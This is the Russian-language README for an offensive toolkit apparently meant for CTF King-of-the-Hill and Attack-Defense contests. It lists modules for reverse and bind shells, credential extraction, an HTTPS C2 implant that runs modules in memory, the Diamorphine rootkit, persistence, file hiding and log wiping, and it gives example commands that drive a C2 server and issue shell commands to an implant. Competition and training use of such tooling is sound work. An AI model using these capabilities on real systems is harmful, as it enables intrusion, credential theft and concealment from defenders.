# <font color="#ff0000">░▒▓ PROJECT BLACKWALL ▓▒░</font>

> <font color="#ff5a5a">*"It is you who should be following orders, not I."*</font>

---

## <font color="#ff0037">⚡ MX:// OVERVIEW</font>

<font color="#ff0000">**PROJECT BLACKWALL**</font>

---

## <font color="#ff0037">🆕 MX:// WHAT'S NEW // 2026.11</font>

- **Attack-Defense / AD** (`-A`): слой для финала Кубка CTF России 2026 — инвентарь, health `UP/CORRUPT/MUMBLE/DOWN`, свой мини-чекер, патчи с авто-откатом, пассивная разведка по логам ctf_proxy, роли и дашборд. Не дублирует S4DFarm: сабмит остаётся в фарме. Подробности: [`ad/README.md`](ad/README.md).
- **HTTPS C2 / Stage-0** (`-X`): защищённый канал «контроллер ↔ холм» с TLS 1.2+, пиннингом сертификата (CA + SHA256 fingerprint) и HMAC-подписью каждого запроса.
- **Anti-replay**: timestamp + nonce + окно 5 минут, nonce-кэш на сервере.
- **Модульная догрузка**: stage-0 несёт только стартовый набор (`recon`), остальные модули прилетают по HTTPS и исполняются из памяти. Новые модули можно регистрировать на лету через `add-module`.
- **Запечатанные модули**: authenticated-encryption на HMAC-SHA256, shell/python — через stdin, ELF — через `memfd_create`.
- **mTLS** (`--c2-mtls`): клиентский сертификат, подписанный тем же pinned CA.
- **Diamorphine**: опциональный LKM-модуль `diamorphine` собирает/загружает руткит, патчит `MAGIC_PREFIX` на `blk_`, скрывает `blk_kit`, умеет `hide-pid | give-root | toggle | unload`.
- **Скоупинг секретов**: `BW_SECRET_B64` / `BW_CA_PEM_B64` получает только модуль с `# SECRET: 1` (сейчас — `persist`); `recon` больше не светит их в `env`.
- **Тематика вывода**: C2-баннеры, цветной `[C2]`, финальные цитаты ИИ в `build / server / ctl / stage / -B`.
- **Фикс `-B`**: нижняя линия быстрого аудита снова окрашена (была опечатка `${TXT_}`), добавлена финальная цитата.
- Подробное руководство: [`king/c2/README.md`](king/c2/README.md).
- Полный список изменений: [`CHANGELOG.md`](CHANGELOG.md).

---

## <font color="#ff0037">☣️ MX:// MODULE CAPABILITIES</font>

Модульность системы обеспечивается изолированными демонами (`daemons/`):

| Модуль | Флаг | Описание и функции |
| :--- | :---: | :--- |
| **<font color="#ff5a5a">Recon Daemon</font>** | `-r` | Глубокое сканирование портов (`nmap`), определение сервисов и проверка на фаерволы-ловушки (SYN Proxy / Tarpit mitigation). |
| **<font color="#ff5a5a">Web Fuzzer & Meta</font>** | `-w` | Параллельный брутфорс директорий (`ffuf`), виртуальных хостов (VHOSTs), анализ SSL SAN, `robots.txt` и HTML-комментариев разработчиков. |
| **<font color="#ff5a5a">Leak Extractor</font>** | `-e` | Автоматический поиск чувствительных файлов конфигураций (`.env`, `config.php.bak`, `.git/config`) и извлечение учетных данных. |
| **<font color="#ff5a5a">Payload Generator</font>** | `-p` | Генерация оптимизированных реверс-шеллов (Bash, Base64, Python PTY) с привязкой к активным интерфейсам (HTB VPN / Tailscale / LAN). |
| **<font color="#ff5a5a">Post-Exploitation</font>** | `-d` | Локальный сервер доставки скриптов повышения привилегий (`linpeas.sh` / `winpeas.exe`) в оперативную память цели без следов на диске. |
| **<font color="#ff5a5a">Crypto Decrypter</font>** | `-c` | Автономный модуль аппаратного расшифрования хэшей через `hashcat` (MD5, SHA1, NTLM, SHA512crypt) с авто-конвертацией WSL-путей. |
| **<font color="#ff5a5a">Airwave Recon</font>** | `-S` | Беспроводной спектральный сканер (`aircrack-ng` / `airodump-ng`), автоматическое управление мощностью адаптера (20 dBm) и захват Handshake/PMKID. |
| **<font color="#ff5a5a">Wireless Decrypter</font>** | `-W` | 6-этапный конвейер взлома WPA2/WPA3 (8-значные маски, словари с правилами `best66`, мобильные префиксы, гибридные атаки). |
| **<font color="#ff5a5a">Shadow Listener</font>** | `-l` | Сервер приемника вычислительного узла (Python HTTP REST API на порту `9999`) для удаленной выгрузки дампа с Termux/ноутбука на GPU-риг. |
| **<font color="#ff5a5a">Bind Forge</font>** | `-k` / `-K` | KOTH: генерация bind-шеллов (PHP, bash `/dev/tcp`, nc, socat, python3) для сервисов без маршрута обратно. |
| **<font color="#ff5a5a">Capture Engine</font>** | `-G` | Захват холма **своим** токеном, ответ `captured/protected`, запечатывание seed для автовосстановления. |
| **<font color="#ff5a5a">Leader of the Pack</font>** | `-Y` | Watchdog-флок: 8 независимых arm'ов, cron / cron.d / cron.daily / spool, systemd-таймер, `ld.so.preload`, кервер по pid. |
| **<font color="#ff5a5a">Shadow Presence</font>** | `-E` | `hide.so` (readdir/open/readdir64), `net.so`, затирание логов и истории. |
| **<font color="#ff5a5a">Troll Sabotage</font>** | `-T` | Обратная порча инструментария (`chmod o-x`, alias-замедлители), гайд по `disable_functions`. |
| **<font color="#ff5a5a">Wall</font>** | `-Z` | Ротация паролей, `authorized_keys`, iptables-цепочка `BLK_IN`, `sudoers.d`. |
| **<font color="#ff5a5a">Ring-3 Hook</font>** | `-o` | Разведка и хук бинаря захвата: `map`, `uid` (geteuid→0), `token` (подмена argv в `execve`). |
| **<font color="#ff5a5a">HTTPS C2 / Stage-0</font>** | `-X` | TLS-пиннинг, HMAC-подпись, anti-replay, зашифрованные модули в памяти, mTLS, модульная догрузка. |
| **<font color="#ff5a5a">Post-Root Check</font>** | `-C` | SUID/SGID, capabilities, cron, writable `/etc`, `/proc/1/environ`, поиск флагов. |
| **<font color="#ff5a5a">Attack-Defense / AD</font>** | `-A` | Кубок 2026: health/patch/probe/watch, пассивный proxy без фильтрации чужого трафика; работает без root. |

---

## <font color="#ff0037">📐 MX:// DIRECTORY ARCHITECTURE</font>

![Architecture Tree](assets/tree.svg)

Дополнительно для формата King of the Hill: `king/` (бойстанция), `king/README.md` (руководство и плейбук), `assets/koth_terminal.svg` (превью). Для Attack-Defense: `ad/` (модули), `ad/README.md` (чеклист и запреты по регламенту).

---

## <font color="#ff0037">🛠️ MX:// PREREQUISITES & DEPENDENCIES</font>

Для корректной работы всех подсистем Чёрного заслона требуются следующие компоненты Linux / WSL2:

### <font color="#ff4100">Основные утилиты</font>
```bash
sudo apt update && sudo apt install -y \
    nmap ffuf jq curl python3 pnetcat net-tools iproute2 searchsploit
```

### <font color="#ff4100">Беспроводной модуль (Wireless Spectrum)</font>
```bash
sudo apt install -y \
    aircrack-ng hcxtools iw wireless-tools
```

### <font color="#ff4100">HTTPS C2 / Stage-0</font>
```bash
sudo apt install -y openssl python3 gcc make
# Diamorphine (optional) needs matching headers:
sudo apt install -y "linux-headers-$(uname -r)"
```

### <font color="#ff4100">Движок ускорения CUDA (WSL2 / Linux Hashcat)</font>
Для быстрого подбора паролей требуется установленный `hashcat` на хостовой машине Windows (`C:\hashcat\hashcat.exe`) или в системном `PATH`.

---

## <font color="#ff0037">🚀 MX:// INSTALLATION & SETUP</font>

1. **Клонирование репозитория:**
```bash
git clone https://github.com/avoidme12/project-blackwall.git
cd avoidme12-project-blackwall
```

2. **Настройка прав доступа:**
```bash
chmod +x blackwall.sh core/*.sh daemons/*.sh king/*.sh
```

---

## <font color="#ff0037">📖 MX:// USAGE GUIDE & EXAMPLES</font>

### Синтаксис запуска:
```bash
sudo ./blackwall.sh -t <IP> [ОПЦИИ]
```

### Примеры сценариев:

* **<font color="#ff5a5a">Полный комплекс разведки хоста (Recon + Web Fuzz + Leak Extraction):</font>**
  ```bash
  sudo ./blackwall.sh -t 10.129.248.117 -n paperwork -r -w -e
  ```

* **<font color="#ff5a5a">Генерация реверс-шеллов и запуск сервера доставки LinPEAS:</font>**
  ```bash
  sudo ./blackwall.sh -t 10.129.248.117 -p -d
  ```

* **<font color="#ff5a5a">Беспроводное сканирование эфира и перехват Handshake:</font>**
  ```bash
  sudo ./blackwall.sh -S
  ```

* **<font color="#ff5a5a">Запуск автономного узла вычислений (Shadow Listener на GPU-сервере):</font>**
  ```bash
  sudo ./blackwall.sh -l
  ```

* **<font color="#ff5a5a">King of the Hill: полный цикл захвата (bind → capture → hydra → shadow → wall):</font>**
  ```bash
  sudo ./blackwall.sh -k -t 10.10.10.50 -p 4242
  sudo ./blackwall.sh -G route -t 10.10.10.50 --token $TEAM_TOKEN
  sudo ./blackwall.sh -Y -t 10.10.10.50 --token $TEAM_TOKEN
  sudo ./blackwall.sh -E -t 10.10.10.50
  sudo ./blackwall.sh -Z -t 10.10.10.50 --pubkey ~/.ssh/id_ed25519.pub
  ```

* **<font color="#ff5a5a">KOTH-справка и статус флока:</font>**
  ```bash
  ./blackwall.sh -H
  ./blackwall.sh -Y --status
  ```

* **<font color="#ff5a5a">HTTPS C2: сборка, сервер и операторский пульт:</font>**
  ```bash
  sudo ./blackwall.sh -X build  -q --c2-host 10.10.14.7 --c2-port 8443
  sudo ./blackwall.sh -X server -q --c2-host 10.10.14.7 --c2-port 8443
  ./blackwall.sh -X ctl -- sessions
  ./blackwall.sh -X ctl -- shell s-1a2b3c4d 'id; hostname'
  ./blackwall.sh -X ctl -- module s-1a2b3c4d recon
  ```

  Stage-0 — минимальный имплант (~25 KB) с TLS-пиннингом и HMAC-подписью.
  Модули (`recon`, `persist`, `shadow`, `wall`, `capture`, `troll`,
  `diamorphine`) догружаются по HTTPS, расшифровываются в памяти и не
  оставляют файлов на диске. Подробности: `king/c2/README.md`.

---

## <font color="#ff0037">☣️ MX:// TERMINAL PREVIEW & AI LOGS</font>

![Terminal Interface](assets/terminal.svg)

При перегреве вычислений и смене фаз GPU автоматически запускаются протоколы терморегуляции:

![Thermal Control](assets/box.svg)

---

## <font color="#ff0037">⚠️ MX:// DISCLAIMER</font>

![Legal Disclaimer](assets/disclaimer.svg)

---

<p align="center">
  <sub><font color="#ff2244">PROJECT BLACKWALL // CYNOSURE MILITECH ARCHIVES // 2026</font></sub>
</p>
